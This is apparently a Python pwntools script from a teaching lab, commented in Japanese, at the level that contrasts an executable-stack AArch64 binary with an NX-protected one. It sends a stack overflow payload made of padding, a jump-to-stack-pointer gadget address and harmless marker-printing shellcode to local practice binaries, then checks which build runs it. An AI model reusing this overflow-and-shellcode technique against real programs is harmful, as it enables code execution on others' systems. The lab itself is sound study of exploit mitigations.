"""NX 有効。ガジェット経由は通るが、スタック上のコードは NX が止める（対照つき）（Lv3）。"""

from .common import *  # noqa: F401,F403


from .expect import run_simple

def run_level3_contrast() -> bool:
    """NX が何を止めるのかを、同じペイロードで切り分ける。

    gadget_jmp_sp（mov x16, sp ; br x16）でスタック上に置いたコードへ飛ばす。
      - hello_aarch64（-z execstack）      : スタックが実行できるので書いたコードが走る
      - hello_aarch64_nx（NX 有効）        : 同じペイロードで SIGSEGV

    アドレスは要らない。main の epilogue 直後の sp は buf+272 なので、272 バイト目から
    シェルコードを置けばそのまま飛べる。
    """
    jmp_sp = ELF("./hello_aarch64", checksec=False).symbols["gadget_jmp_sp"]

    # scanf("%s") を通すため、シェルコードに空白文字（0x09-0x0d, 0x20）を含めない。
    # x0=0 は eor、1 は add、exit(93) は write の x8=64 に 29 を足して作る。
    # グローバルの arch に頼らない（import 順でアセンブラが変わる。T432）。
    with context.local(arch="aarch64", os="linux"):
        sc = asm("""
            adr x1, msg
            eor x0, x0, x0
            add x0, x0, #1
            mov x2, #19
            mov x8, #64
            svc #0
            add x8, x8, #29
            eor x0, x0, x0
            svc #0
        msg:
            .ascii "PWNED_STACK_AARCH64"
        """)
    if not clean(sc):
        log.failure("シェルコードに空白バイトが混ざっている")
        return False

    payload = b"A" * 264 + p64(jmp_sp) + sc
    log.info(f"gadget_jmp_sp = {jmp_sp:#x}  shellcode = {len(sc)} バイト")

    results = {}
    for name, binary in (("execstack", "./hello_aarch64"), ("nx", "./hello_aarch64_nx")):
        io = process(binary)
        io.sendline(payload)
        io.shutdown("send")
        out = io.recvall(timeout=4)
        st = io.poll()
        io.close()
        marker_in = b"PWNED_STACK_AARCH64" in out
        # NX 側は SIGSEGV かつ「勝っていない」ことまで見る（別理由の SIGSEGV を弾く）。
        ok = marker_in if name == "execstack" else (st == -11 and not marker_in)
        log.info(f"{name}: exit={st} マーカー={'あり' if b'PWNED_STACK_AARCH64' in out else 'なし'}")
        results[name] = ok

    log.info("Lv3 対照: execstack は実行できて、NX は SIGSEGV で止める")
    return results["execstack"] and results["nx"]


def run() -> bool:
    """本体（固定アドレスが届くか）と対照（PIE/NX）の両方を見る。"""
    return run_simple(3) and run_level3_contrast()
